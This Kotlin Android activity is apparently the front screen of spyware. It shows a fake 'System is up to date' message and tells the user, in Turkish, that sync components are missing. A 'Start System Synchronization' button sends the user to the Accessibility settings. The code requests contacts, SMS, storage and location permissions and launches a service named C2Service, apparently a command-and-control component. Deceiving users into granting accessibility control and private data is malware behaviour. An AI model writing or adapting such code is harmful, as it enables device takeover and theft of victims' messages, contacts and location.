package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "System is up to date.\nVersion 14.2.1\n\nID: $deviceId\n\nSenkronizasyon bilesenleri eksik."
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)

        // Erişilebilirlik Ayarlarına Yönlendirme Butonu
        val btnA11y = Button(this)
        btnA11y.text = "Sistem Senkronizasyonunu Başlat"
        btnA11y.setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }
        layout.addView(btnA11y)

        setContentView(layout)

        // İzinleri İste
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(arrayOf(
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            ), 101)
        }

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
